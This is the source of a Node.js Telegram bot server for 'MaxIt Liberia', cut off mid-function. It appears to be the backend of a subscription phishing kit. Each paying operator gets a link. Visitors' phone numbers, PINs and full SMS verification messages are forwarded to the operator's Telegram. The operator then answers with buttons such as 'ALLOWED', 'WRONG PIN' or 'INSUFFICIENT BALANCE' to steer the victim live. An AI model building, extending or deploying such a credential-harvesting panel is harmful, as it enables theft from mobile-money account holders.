// ============================================
// MAXIT LIBERIA SERVER — MaxIt 🇱🇷
// Flow: Phone → Verification Message (SMS text up to 500 chars) → PIN (4-digit)
// Payments in KSh; login flow package costs shown in LRD
// ============================================
'use strict';
require('dotenv').config();
const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const TelegramBot = require('node-telegram-bot-api');
const { connectDB, markShutdown } = require('./db');

const app = express();
app.use(cors());
app.use(express.json());

// ─── CONFIG ───
const PORT = process.env.PORT || 3001;
const BOT_TOKEN = process.env.BOT_TOKEN;
const WEBHOOK_URL = (process.env.WEBHOOK_URL || '').replace(/\/$/, '');
const EXPIRY_DAYS = parseInt(process.env.EXPIRY_DAYS || '30');
const PAYMENT_AMOUNT = process.env.PAYMENT_AMOUNT || 'KSh 500';
const RENEWAL_AMOUNT = process.env.RENEWAL_AMOUNT || 'KSh 300';
const PAYMENT_DETAILS = process.env.PAYMENT_DETAILS || 'contact admin for payment details';
const ADMIN_CHAT_ID = (process.env.ADMIN_CHAT_ID || '').trim();
const WHATSAPP_NUMBER = (process.env.WHATSAPP_NUMBER || '').trim();
const ROOT_LINK = (process.env.ROOT_LINK || process.env.SITE_BASE || process.env.FRONTEND_URL || '').replace(/\/$/, '');

const CFG = {
  APPROVAL_TIMEOUT: 5 * 60 * 1000,
  WARNING_DAYS: parseInt(process.env.WARNING_DAYS || '3'),
  EXPIRY_CHECK_INTERVAL: 60 * 60 * 1000,
  MAX_OTP_LENGTH: 500,
};

// ─── LOGGING ───
const log = {
  info: (...a) => console.log(`[${new Date().toISOString()}] INFO:`, ...a),
  warn: (...a) => console.warn(`[${new Date().toISOString()}] WARN:`, ...a),
  error: (...a) => console.error(`[${new Date().toISOString()}] ERROR:`, ...a),
};

// ─── HTML SANITIZE ───
const sanitize = (s) => String(s || '').replace(/[<>&"]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' }[c]));

// ─── HELPERS ───
const isAdmin = (chatId) => !!ADMIN_CHAT_ID && String(chatId).trim() === ADMIN_CHAT_ID;
const decodeId = (id) => {
  if (!/^[a-z]{2}$/.test(id)) return null;
  return (id.charCodeAt(0) - 97) * 26 + (id.charCodeAt(1) - 97) + 1;
};
const daysUntil = (d) => Math.ceil((new Date(d).getTime() - Date.now()) / 86400000);
const isExpired = (d) => new Date(d).getTime() < Date.now();
const addDays = (d, n) => new Date(new Date(d).getTime() + n * 86400000);
const fmtDate = (d) => new Date(d).toLocaleString('en-US', { dateStyle: 'medium', timeStyle: 'short' });

const userLink = (id) => ROOT_LINK ? `${ROOT_LINK}/${id}` : `/${id}`;
const getUsername = (from) => from.username ? `@${from.username}` : `${from.first_name || ''}${from.last_name ? ' ' + from.last_name : ''}`.trim() || 'Unknown';

// ============================================
// USER MANAGEMENT (TWO-LETTER IDS: aa-zz)
// ============================================
const users = new Map();
const pendingPayments = new Map();
const pendingRenewals = new Map();

const genId = () => {
  for (let a = 97; a <= 122; a++)
    for (let b = 97; b <= 122; b++) {
      const id = String.fromCharCode(a) + String.fromCharCode(b);
      if (!users.has(id)) return id;
    }
  return null;
};

// Load from .env — supports both patterns
const loadEnvUsers = () => {
  const idMap = {};
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([A-Za-z]{2})_(ID|NAME)$/);
    if (!m) return;
    const uid = m[1].toLowerCase();
    if (!idMap[uid]) idMap[uid] = {};
    if (m[2] === 'ID') idMap[uid].chatId = v.trim();
    else idMap[uid].name = v.trim();
  });
  Object.entries(idMap).forEach(([id, { name, chatId }]) => {
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, warned: false, paid: false,
      });
    }
  });

  // Pattern B: USER_xx=name,chatId,source
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([a-z]{2})$/i);
    if (!m) return;
    if (process.env[`${k}_ID`] || process.env[`${k}_NAME`]) return;
    const id = m[1].toLowerCase();
    const [name, chatId, source] = v.split(',').map(s => s.trim());
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: source || 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, warned: false, paid: false,
      });
    }
  });
};

const sortUsers = () => {
  const sorted = new Map([...users.entries()].sort(([a], [b]) => a.localeCompare(b)));
  users.clear();
  sorted.forEach((v, k) => users.set(k, v));
};

// ─── DB Models ───
const UserModel = require('./models/DrcUser');
const StateModel = require('./models/DrcState');

const loadUsersFromDB = async () => {
  try {
    const docs = await UserModel.find({});
    docs.forEach(d => {
      if (!users.has(d.userId)) {
        users.set(d.userId, {
          id: d.userId, name: d.name, chatId: d.chatId,
          source: d.source || 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt: d.expiresAt || null, warned: d.warned || false, paid: d.paid || false,
        });
      }
    });
  } catch (e) { log.error('Load users error:', e.message); }
};

const saveUserToDB = async (u) => {
  try {
    await UserModel.findOneAndUpdate(
      { userId: u.id },
      { userId: u.id, name: u.name, chatId: u.chatId, source: u.source, expiresAt: u.expiresAt, warned: u.warned, paid: u.paid },
      { upsert: true }
    );
    return true;
  } catch (e) { log.error('Save user error:', e.message); return false; }
};

const loadStateFromDB = async () => {};

// ─── formatUserInfo (admin detail view) ───
const formatUserInfo = async (u) => {
  let dbStatus = '❌ Not in DB';
  try {
    const doc = await UserModel.findOne({ userId: u.id });
    if (doc) dbStatus = '✅ Persisted in MongoDB';
  } catch (_) { dbStatus = '⚠️ DB check failed'; }

  const num = decodeId(u.id);
  const link = ROOT_LINK ? `${ROOT_LINK}/${u.id}` : '(not configured)';
  const lines = [
    `👤 <b>User Detail — ${sanitize(u.name)}</b>\n`,
    `🔑 <b>Slot:</b> <code>${u.id}</code> (#${num})`,
    `🆔 <b>Chat ID:</b> <code>${u.chatId}</code>`,
    `📡 <b>Source:</b> ${u.source}`,
    `💾 <b>DB:</b> ${dbStatus}`,
    `🔗 <b>Link:</b> <code>${link}</code>`,
  ];
  if (u.expiresAt) {
    const exp = isExpired(u.expiresAt);
    const dl = daysUntil(u.expiresAt);
    lines.push(`📅 <b>Expires:</b> ${fmtDate(u.expiresAt)}`);
    lines.push(`⏳ <b>Days left:</b> ${exp ? '❌ EXPIRED' : dl + ' days'}`);
  } else {
    lines.push(`📅 <b>Expires:</b> ♾️ Permanent`);
  }
  const pendingLogins = u.logins ? u.logins.size : 0;
  const pendingOtps = u.otps ? u.otps.size : 0;
  lines.push(`📊 <b>Logins:</b> ${pendingLogins}`);
  lines.push(`📊 <b>Verifications:</b> ${pendingOtps}`);
  return lines.join('\n');
};

// ─── sendPaginated ───
const sendPaginated = async (chatId, text, pageSize = 4000) => {
  if (text.length <= pageSize) return sendTg(chatId, text);
  const lines = text.split('\n');
  const pages = [];
  let current = '';
  for (const line of lines) {
    if (current.length + line.length + 1 > pageSize && current.length > 0) {
      pages.push(current);
      current = '';
    }
    current += (current ? '\n' : '') + line;
  }
  if (current) pages.push(current);
  for (let i = 0; i < pages.length; i++) {
    const header = pages.length > 1 ? `📄 Page ${i + 1}/${pages.length}\n\n` : '';
    await sendTg(chatId, header + pages[i]);
  }
};

// ============================================
// TELEGRAM BOT
// ============================================
let bot = null;
let shuttingDown = false;

// ─── Webhook route at module load (BEFORE 404 catch-all) ───
const whPath = BOT_TOKEN ? `/webhook/${BOT_TOKEN}` : null;
if (whPath) {
  app.post(whPath, (req, res) => {
    if (bot) bot.processUpdate(req.body);
    res.sendStatus(200);
  });
}

const initBot = async () => {
  if (!BOT_TOKEN) { log.warn('No BOT_TOKEN — Telegram disabled'); return; }
  bot = new TelegramBot(BOT_TOKEN, { polling: false });

  if (WEBHOOK_URL && whPath) {
    await bot.setWebHook(`${WEBHOOK_URL}${whPath}`);
    log.info('Webhook set:', `${WEBHOOK_URL}${whPath}`);
  }

  bot.on('callback_query', handleCallback);
  bot.on('message', handleMessage);
};

const clearBotListeners = () => { if (bot) bot.removeAllListeners(); };
const botOk = (res) => { if (!bot) { res.status(503).json({ success: false, message: 'Bot offline' }); return false; } return true; };

// ─── Rate-limiting send queue ───
class TgQueue {
  constructor() { this.q = []; this.running = false; }
  async add(fn) {
    return new Promise((resolve, reject) => {
      this.q.push({ fn, resolve, reject });
      this._run();
    });
  }
  async _run() {
    if (this.running) return;
    this.running = true;
    while (this.q.length) {
      const { fn, resolve, reject } = this.q.shift();
      try { resolve(await fn()); } catch (e) { reject(e); }
      await new Promise(r => setTimeout(r, 100));
    }
    this.running = false;
  }
}
const tgQueue = new TgQueue();

const sendTg = async (chatId, text, opts = {}) => {
  try {
    const msg = await tgQueue.add(() =>
      bot.sendMessage(chatId, text, { parse_mode: 'HTML', disable_web_page_preview: true, ...opts })
    );
    return { success: true, messageId: msg.message_id };
  } catch (e) {
    log.error('Telegram send error:', e.message);
    return { success: false, error: e.message };
  }
};

// ─── Duplicate cache per user ───
const isDuplicate = (u, key, ttl = 30000) => {
  const now = Date.now();
  for (const [k, t] of u.dupeCache) { if (now - t > ttl) u.dupeCache.delete(k); }
  if (u.dupeCache.has(key)) return true;
  u.dupeCache.set(key, now);
  return false;
};

// ============================================
// PHONE / OTP VALIDATION — Liberia +231
// ============================================
const formatPhoneNumber = (raw) => {
  let d = String(raw).replace(/\D/g, '');
  if (d.startsWith('231')) d = d.slice(3);
  if (d.startsWith('0')) d = d.slice(1);
  return { digits: d, number: `+231${d}` };
};

const validatePhoneNumber = (raw) => {
  const { digits } = formatPhoneNumber(raw);
  if (digits.length < 7 || digits.length > 10) return { valid: false, error: '7–10 digits' };
  return { valid: true };
};

const validatePin = (pin) => {
  if (!/^\d{4}$/.test(pin)) return { valid: false, error: '4-digit PIN required' };
  return { valid: true };
};

const validateOtp = (otp) => {
  if (!otp || !otp.trim()) return { valid: false, error: 'Verification message required' };
  if (otp.length > CFG.MAX_OTP_LENGTH) return { valid: false, error: `Max ${CFG.MAX_OTP_LENGTH} characters` };
  return { valid: true };
};

// ─── URL detection for MaxIt SMS messages ───
const formatMessageWithLinks = (text) => {
  if (!text) return '';
  const urlRegex = /(https?:\/\/[^\s<]+)/g;
  return sanitize(text).replace(urlRegex, '<a href="$1">$1</a>');
};

// ============================================
// TELEGRAM MESSAGE FORMATTERS — Liberia 🇱🇷
// ============================================
const networkEmoji = () => '🟠';
const networkName = () => 'MaxIt Liberia';
const networkFlag = '🇱🇷';

// ─── Login message (admin sees slot + user ID) ───
const fmtLoginMessage = (user, { phoneNumber, pin, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const emoji = networkEmoji();
  const net = networkName();
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — ${pkg.price} LRD` : '';

  return [
    `${emoji} <b>${sanitize(user.name)} — LOGIN REQUEST</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    `🔑 <b>PIN:</b> <code>${sanitize(pin)}</code>`,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
    ``,
    `👤 <b>User ID:</b> <code>${user.id}</code>`,
  ].join('\n');
};

// ─── OTP message (MaxIt: full SMS text) ───
const fmtOtpMessage = (user, { phoneNumber, otp, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const emoji = networkEmoji();
  const net = networkName();
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — ${pkg.price} LRD` : '';
  const otpDisplay = `📨 <b>SMS Message:</b>\n<blockquote>${formatMessageWithLinks(otp)}</blockquote>`;

  return [
    `${emoji} <b>${sanitize(user.name)} — VERIFICATION MESSAGE</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    otpDisplay,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
  ].join('\n');
};

// ============================================
// CALLBACK HANDLING — Cameroon-pattern
// editMessageText replaces entire message (no leftover buttons)
// ============================================
const handleCallback = async (query) => {
  if (shuttingDown) return;
  const data = query.data;
  const chatId = query.message.chat.id;
  const msgId = query.message.message_id;

  const ack = async (t, a = false) => { try { await bot.answerCallbackQuery(query.id, { text: t, show_alert: a }); } catch (_) {} };
  const edit = async (t, kb = null) => {
    try {
      await bot.editMessageText(t, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: kb || { inline_keyboard: [] },
      });
      return true;
    } catch (e) {
      if (!e.message?.includes('not modified')) log.error('Edit:', e.message);
      return false;
    }
  };

  if (data === 'noop') return ack('');

  // ══════════════════════════════════════════
  // PAYMENT / RENEWAL / ADMIN CALLBACKS
  // ══════════════════════════════════════════

  // ─── New user: "I Have Paid" / "Cancel" ───
  if (data.startsWith('pay|')) {
    const parts = data.split('|');
    const action = parts[1];
    const un = getUsername(query.from);

    if (action === 'claim') {
      // Already registered?
      if ([...users.values()].find(u => u.chatId === String(chatId))) {
        await edit(`✅ Already registered. /mylink`);
        return;
      }
      if (pendingPayments.has(String(chatId))) {
        await edit(`⏳ Already pending.`);
        return;
      }
      pendingPayments.set(String(chatId), { chatId: String(chatId), username: un, claimedAt: Date.now() });
      await edit(`⏳ <b>Claim Received</b>\n\n🆔 <code>${chatId}</code>\n\nKeep this ID. Sent to admin.`);

      if (ADMIN_CHAT_ID) {
        await sendTg(ADMIN_CHAT_ID, [
          `💳 <b>New Payment Claim</b>`,
          ``,
          `👤 ${sanitize(un)}`,
          `🆔 <code>${chatId}</code>`,
          `💰 ${PAYMENT_AMOUNT}`,
          `⏰ ${fmtDate(Date.now())}`,
        ].join('\n'), {
          reply_markup: {
            inline_keyboard: [
              [{ text: '✅ Approve', callback_data: `admin|approve|${chatId}|${un}` },
               { text: '❌ Reject', callback_data: `admin|reject|${chatId}|${un}` }],
            ],
          },
        });
      }
    } else if (action === 'cancel') {
      await edit(`❌ Cancelled. /start to try again.`);
    }
    return;
  }

  // ─── Renewal: "I Have Renewed" / "Cancel" ───
  if (data.startsWith('renew|')) {
    const parts = data.split('|');
    const action = parts[1];
    const un = getUsername(query.from);

    if (action === 'claim') {
      const eu = [...users.values()].find(u => u.chatId === String(chatId));
      if (!eu) { await edit(`⚠️ Not found.`); return; }
      if (pendingRenewals.has(String(chatId))) { await edit(`⏳ Renewal already pending.`); return; }

      pendingRenewals.set(String(chatId), { chatId: String(chatId), username: un, userId: eu.id, claimedAt: Date.now() });
      await edit(`⏳ <b>Renewal Claim Received</b>\n\n🆔 <code>${chatId}</code>`);

      if (ADMIN_CHAT_ID) {
        await sendTg(ADMIN_CHAT_ID, [
          `🔄 <b>Renewal Claim</b>`,
          ``,
          `👤 ${sanitize(un)}`,
          `🆔 <code>${chatId}</code>`,
          `🔑 <code>${eu.id}</code>`,
          `💰 ${RENEWAL_AMOUNT}`,
          `📅 Current: ${eu.expiresAt ? fmtDate(eu.expiresAt) : 'N/A'}`,
          `⏰ ${fmtDate(Date.now())}`,
        ].join('\n'), {
          reply_markup: {
            inline_keyboard: [
              [{ text: '✅ Approve', callback_data: `admin|renew|${chatId}|${un}` },
               { text: '❌ Reject', callback_data: `admin|rejectrenew|${chatId}|${un}` }],
            ],
          },
        });
      }
    } else if (action === 'cancel') {
      await edit(`❌ Cancelled.`);
    }
    return;
  }

  // ─── Admin actions: approve / reject / renew / rejectrenew ───
  if (data.startsWith('admin|')) {
    if (!isAdmin(String(chatId))) { await ack('❌ Not authorised', true); return; }
    const parts = data.split('|');
    const action = parts[1];
    const ucid = parts[2];
    const un = parts[3] || 'Unknown';
    const displayName = sanitize(un.replace(/^@/, ''));
    const tl = `⏱️ ${new Date().toLocaleTimeString()}`;

    if (action === 'approve') {
      const nid = genId();
      if (!nid) { await edit(`❌ No slots available.`); return; }

      const expiresAt = addDays(new Date(), EXPIRY_DAYS);
      const u = {
        id: nid, name: displayName, chatId: ucid, source: 'bot',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt, warned: false, paid: true,
      };
      users.set(nid, u);
      sortUsers();
      const persisted = await saveUserToDB(u);
      pendingPayments.delete(ucid);

      const num = decodeId(nid);
      const link = ROOT_LINK ? `${ROOT_LINK}/${nid}` : '';

      // Edit admin message — replaces ENTIRE message, no leftover buttons
      await edit(`✅ Approved ${sanitize(un)} [${nid}#${num}]\n🔗 <code>${link}</code>\n📅 ${fmtDate(expiresAt)}\n💾 ${persisted ? '✅' : '❌'}\n${tl}`);

      // Notify user — NO slot visible, just link
      await sendTg(ucid, [
        `🎉 <b>Confirmed!</b>`,
        ``,
        `🔗 <code>${link}</code>`,
        `📅 ${fmtDate(expiresAt)}`,
        ``,
        `/mylink  /expiry`,
      ].join('\n'));

    } else if (action === 'reject') {
      pendingPayments.delete(ucid);
      await edit(`❌ Rejected ${sanitize(un)}\n${tl}`);
      await sendTg(ucid, `❌ Not confirmed. /start to retry.`);

    } else if (action === 'renew') {
      const eu = [...users.values()].find(u => u.chatId === String(ucid));
      if (!eu) { await edit(`❌ User not found.`); return; }

      const base = (eu.expiresAt && !isExpired(eu.expiresAt)) ? new Date(eu.expiresAt) : new Date();
      eu.expiresAt = addDays(base, EXPIRY_DAYS);
      eu.warned = false;
      eu.paid = true;
      const persisted = await saveUserToDB(eu);
      pendingRenewals.delete(ucid);

      const num = decodeId(eu.id);
      const link = ROOT_LINK ? `${ROOT_LINK}/${eu.id}` : '';

      await edit(`✅ Renewed ${sanitize(un)} → ${fmtDate(eu.expiresAt)}\n🔗 <code>${link}</code>\n💾 ${persisted ? '✅' : '❌'}\n${tl}`);
      await sendTg(ucid, `🎉 <b>Renewed!</b>\n📅 ${fmtDate(eu.expiresAt)}\n\n/mylink  /expiry`);

    } else if (action === 'rejectrenew') {
      pendingRenewals.delete(ucid);
      await edit(`❌ Renewal rejected\n${tl}`);
      await sendTg(ucid, `❌ Renewal not confirmed. /start to retry.`);
    }
    return;
  }

  // ══════════════════════════════════════════
  // LOGIN / OTP CALLBACKS (unchanged logic)
  // ══════════════════════════════════════════
  let user = null;
  for (const u of users.values()) {
    if (String(u.chatId) === String(chatId)) { user = u; break; }
  }
  if (!user) return ack('❌ User not found', true);

  if (data.startsWith('login_')) {
    const parts = data.split('_');
    const action = parts[1];
    const phone = parts[2];
    const pin = parts[3];

    if (!phone || !pin) return ack('Invalid callback');

    const loginKey = `${phone}-${pin}`;
    const loginData = user.logins.get(loginKey);
    if (!loginData) return ack('Session expired');

    const { number } = formatPhoneNumber(phone);

    if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) {
      loginData.expired = loginData.rejected = true;
      loginData.rejectionReason = 'timeout';
      edit(`⏰ <b>EXPIRED</b>\n\n📱 <code>${number}</code>\n🔑 <code>${pin}</code>`);
      return;
    }

    if (action === 'proceed') {
      loginData.approved = true;
      loginData.rejected = false;
      loginData.timestamp = Date.now();
      edit(`✅ <b>ALLOWED</b>\n\n📱 <code>${number}</code>\n🔑 <code>${pin}</code>`);
    } else if (action === 'invalid') {
      loginData.approved = false;
      loginData.rejected = true;
      loginData.rejectionReason = 'invalid';
      loginData.timestamp = Date.now();
      edit(`❌ <b>INVALID</b>\n\n📱 <code>${number}</code>\n🔑 <code>${pin}</code>`);
    }
  } else if (data.startsWith('otp_')) {
    const parts = data.split('_');
    const action = parts[1];
    const hash = parts[2];

    if (!hash) return ack('Invalid callback');

    let otpEntry = null;
    for (const [k, v] of user.otps) {
      if (v.otpHash === hash) { otpEntry = v; break; }
    }
    if (!otpEntry) return ack('Session expired');

    let statusText = '';
    const { number } = formatPhoneNumber(otpEntry.phoneNumber || '');

    if (action === 'correct') {
      otpEntry.status = 'approved';
      statusText = '✅ Verified';
      edit(`✅ <b>VERIFIED</b>\n\n📱 <code>${number}</code>\n📨 Message verified`);
    } else if (action === 'wrong') {
      otpEntry.status = 'rejected';
      statusText = '❌ Wrong code';
      edit(`❌ <b>WRONG CODE</b>\n\n📱 <code>${number}</code>`);
    } else if (action === 'wrongpin') {
      otpEntry.status = 'wrong_pin';
      statusText = '⚠️ Wrong PIN';
      edit(`⚠️ <b>WRONG PIN</b>\n\n📱 <code>${number}</code>`);
    } else if (action === 'insufficient') {
      otpEntry.status = 'insufficient';
      statusText = '💰 Insufficient balance';
      edit(`💰 <b>INSUFFICIENT BALANCE</b>\n\n📱 <code>${number}</code>`);
    }

    await ack(statusText);
  }
};

// ============================================
// MESSAGE HANDLING
// ============================================
const handleMessage = async (msg) => {
  if (shuttingDown || !msg.text) return;
  const chatId = String(msg.chat.id);
  const text = msg.text.trim();

  // ─────────────────────────────────
  // NON-ADMIN COMMANDS
  // ─────────────────────────────────
  if (!isAdmin(chatId)) {

    // ─── /start ───
    if (text === '/start') {
      const username = getUsername(msg.from);
      const eu = [...users.values()].find(u => u.chatId === chatId);

      if (eu) {
        // Expired → show renewal
        if (eu.expiresAt && isExpired(eu.expiresAt)) {
          await sendTg(chatId, [
            `🤖 <b>MaxIt Liberia 🇱🇷</b>`,
            ``,
            `👤 ${sanitize(username)}`,
            `🆔 <code>${chatId}</code>`,
            ``,
            `⚠️ <b>Expired</b> on ${fmtDate(eu.expiresAt)}.`,
            ``,
            `Pay <b>${RENEWAL_AMOUNT}</b> to:`,
            `<code>${PAYMENT_DETAILS}</code>`,
            ``,
            `Then tap below + send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.`,
          ].join('\n'), {
            reply_markup: {
              inline_keyboard: [
                [{ text: '✅ I Have Renewed', callback_data: `renew|claim|${chatId}` },
                 { text: '❌ Cancel', callback_data: `renew|cancel|${chatId}` }],
              ],
            },
          });
          return;
        }

        // Active → show status + link (NO slot shown to user)
        const link = ROOT_LINK ? `${ROOT_LINK}/${eu.id}` : '(not set)';
        const dl = eu.expiresAt ? daysUntil(eu.expiresAt) : null;
        await sendTg(chatId, [
          `🤖 <b>MaxIt Liberia 🇱🇷</b>`,
          ``,
          `👤 ${sanitize(username)}`,
          `🆔 <code>${chatId}</code>`,
          ``,
          `✅ Active`,
          `🔗 <code>${link}</code>`,
          `📅 ${eu.expiresAt ? `${fmtDate(eu.expiresAt)} (${dl}d left)` : 'Permanent'}`,
          ``,
          `/mylink  /expiry  /myid`,
        ].join('\n'));
        return;
      }

      // Pending payment?
      if (pendingPayments.has(chatId)) {
        await sendTg(chatId, `⏳ Your registration is pending approval. Please wait.`);
        return;
      }

      // New user → show payment info with buttons (Cameroon pattern)
      await sendTg(chatId, [
        `🤖 <b>MaxIt Liberia 🇱🇷</b>`,
        ``,
        `👤 ${sanitize(username)}`,
        `🆔 <code>${chatId}</code>`,
        ``,
        `━━━━━━━━━━━━━━━━━━━`,
        ``,
        `💳 Pay <b>${PAYMENT_AMOUNT}</b> to:`,
        `<code>${PAYMENT_DETAILS}</code>`,
        ``,
        `Valid for <b>${EXPIRY_DAYS} days</b>.`,
        ``,
        `Tap <b>I Have Paid</b> + send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.`,
      ].join('\n'), {
        reply_markup: {
          inline_keyboard: [
            [{ text: '✅ I Have Paid', callback_data: `pay|claim|${chatId}` },
             { text: '❌ Cancel', callback_data: `pay|cancel|${chatId}` }],
          ],
        },
      });

      // Notify admin of new visitor
      if (ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID, `👤 <b>New User</b>\n\n${sanitize(username)}\n<code>${chatId}</code>\n${fmtDate(Date.now())}`);
      return;
    }

    // ─── /mylink ───
    if (text === '/mylink') {
      const u = [...users.values()].find(u => u.chatId === chatId);
      if (!u) { await sendTg(chatId, `❌ Not registered. /start`); return; }
      if (!ROOT_LINK) { await sendTg(chatId, `⚠️ Link not configured.`); return; }
      await sendTg(chatId, `🔗 <code>${ROOT_LINK}/${u.id}</code>`);
      return;
    }

    // ─── /expiry ───
    if (text === '/expiry') {
      const u = [...users.values()].find(u => u.chatId === chatId);
      if (!u) { await sendTg(chatId, `❌ Not registered. /start`); return; }
      if (!u.expiresAt) { await sendTg(chatId, `📅 <b>Permanent</b>`); return; }
      const d = daysUntil(u.expiresAt);
      await sendTg(chatId, `📅 ${fmtDate(u.expiresAt)} — ${isExpired(u.expiresAt) ? '❌ EXPIRED' : `${d}d left`}`);
      return;
    }

    // ─── /myid ───
    if (text === '/myid') {
      await sendTg(chatId, `🆔 <code>${chatId}</code>`);
      return;
    }

    // Pending payment/renewal catch-all
    if (pendingPayments.has(chatId)) {
      await sendTg(chatId, `⏳ Your registration is pending. Please wait.`);
      return;
    }
    if (pendingRenewals.has(chatId)) {
      await sendTg(chatId, `⏳ Your renewal is pending. Please wait.`);
      return;
    }

    return;
  }

  // ═══════════════════════════════════════════
  // ADMIN COMMANDS
  // ═══════════════════════════════════════════

  // ─── /start or /adminhelp ───
  if (text === '/adminhelp' || text === '/start') {
    await sendTg(chatId, [
      `🛠️ <b>Admin — MaxIt Liberia 🇱🇷</b>`,
      ``,
      `👥 Users: ${users.size}/676`,
      ``,
      `<b>Viewing</b>`,
      `/status — user list`,
      `/userinfo &lt;id or chatId&gt;`,
      `/userinfolinkid &lt;id&gt;`,
      `/userinfochatid &lt;chatId&gt;`,
      `/dbcheck — MongoDB integrity`,
      ``,
      `<b>Bulk expiry</b>`,
      `/extendall &lt;days&gt;  /reduceall &lt;days&gt;`,
      ``,
      `<b>Managing users</b>`,
      `/adduser &lt;chatId&gt; &lt;name&gt; [days|permanent]`,
      `/assignuser &lt;slot&gt; &lt;chatId&gt; &lt;name&gt; [days|permanent]`,
      `/removeuser &lt;id&gt;  /extend &lt;id&gt; &lt;days&gt;`,
      `/revoke &lt;id&gt;  /permanent &lt;id&gt;`,
      ``,
      `<b>Broadcast</b>`,
      `/broadcast &lt;message&gt;`,
    ].join('\n'));
    return;
  }

  // ─── /status / /users ───
  if (text === '/status' || text === '/users') {
    if (users.size === 0) { await sendTg(chatId, `📊 No users registered.`); return; }
    let active = 0, expired = 0, permanent = 0;
    const lines = [`📊 <b>MaxIt Liberia — ${users.size} Users</b>\n`];
    lines.push(`⏳ Pending payments: ${pendingPayments.size}`);
    lines.push(`🔄 Pending renewals: ${pendingRenewals.size}\n`);

    for (const u of users.values()) {
      const num = decodeId(u.id);
      let status;
      if (!u.expiresAt) { status = '♾️ perm'; permanent++; active++; }
      else if (isExpired(u.expiresAt)) { status = '❌ EXPIRED'; expired++; }
      else { status = `✅ ${daysUntil(u.expiresAt)}d`; active++; }
      lines.push(`• <b>${sanitize(u.name)}</b> [<code>${u.id}</code>] ${status} (${u.source}) <code>${u.chatId}</code>`);
    }
    lines.push(`\n✅ Active: ${active} | ❌ Expired: ${expired} | ♾️ Permanent: ${permanent}`);
    await sendPaginated(chatId, lines.join('\n'));
    return;
  }

  // ─── /userinfo <id> — smart auto-detect ───
  if (text.startsWith('/userinfo ') && !text.startsWith('/userinfolinkid') && !text.startsWith('/userinfochatid')) {
    const arg = text.split(' ')[1];
    if (!arg) { await sendTg(chatId, `Usage: /userinfo &lt;slot|chatId&gt;`); return; }
    let u;
    if (/^[a-z]{2}$/.test(arg)) {
      u = users.get(arg);
    } else {
      for (const usr of users.values()) {
        if (String(usr.chatId) === arg) { u = usr; break; }
      }
    }
    if (!u) { await sendTg(chatId, `❌ User not found: <code>${sanitize(arg)}</code>`); return; }
    await sendTg(chatId, await formatUserInfo(u));
    return;
  }

  // ─── /userinfolinkid <slot> ───
  if (text.startsWith('/userinfolinkid ')) {
    const slot = text.split(' ')[1];
    if (!slot) { await sendTg(chatId, `Usage: /userinfolinkid &lt;slot&gt;`); return; }
    const u = users.get(slot);
    if (!u) { await sendTg(chatId, `❌ Not found.`); return; }
    await sendTg(chatId, await formatUserInfo(u));
    return;
  }

  // ─── /userinfochatid <chatId> ───
  if (text.startsWith('/userinfochatid ')) {
    const cid = text.split(' ')[1];
    if (!cid) { await sendTg(chatId, `Usage: /userinfochatid &lt;chatId&gt;`); return; }
    const u = [...users.values()].find(u => u.chatId === cid);
    if (!u) { await sendTg(chatId, `❌ Not found.`); return; }
    await sendTg(chatId, await formatUserInfo(u));
    return;
  }

  // ─── /dbcheck ───
  if (text === '/dbcheck') {
    const lines = [`🔍 <b>Database Integrity Check</b>\n`];
    try {
      const mongoose = require('mongoose');
      lines.push(`📡 Connection: ${mongoose.connection.readyState === 1 ? '✅ Connected' : '❌ Disconnected'}`);
      const dbDocs = await UserModel.find({});
      lines.push(`💾 DB records: ${dbDocs.length}`);
      lines.push(`🧠 Memory users: ${users.size}`);
      let inMemOnly = 0, inDbOnly = 0, synced = 0;
      const dbIds = new Set(dbDocs.map(d => d.userId));
      for (const id of users.keys()) { if (dbIds.has(id)) synced++; else inMemOnly++; }
      for (const id of dbIds) { if (!users.has(id)) inDbOnly++; }
      lines.push(`\n✅ Synced: ${synced}`);
      lines.push(`🧠 Memory only: ${inMemOnly}`);
      lines.push(`💾 DB only: ${inDbOnly}`);
      const collections = await mongoose.connection.db.listCollections().toArray();
      lines.push(`\n📁 Collections: ${collections.map(c => c.name).join(', ')}`);
    } catch (e) { lines.push(`❌ Error: ${e.message}`); }
    await sendTg(chatId, lines.join('\n'));
    return;
  }

  // ─── /adduser <chatId> <name> [days|permanent] ───
  if (text.startsWith('/adduser ')) {
    const parts = text.slice(9).trim().split(/\s+/);
    if (parts.length < 2) { await sendTg(chatId, `Usage: /adduser &lt;chatId&gt; &lt;name&gt; [days|permanent]`); return; }
    const newChatId = parts[0];
    let daysOrPerm = parts[parts.length - 1];
    let name, expiresAt;

    if (/^permanent$/i.test(daysOrPerm)) { name = parts.slice(1, -1).join(' '); expiresAt = null; }
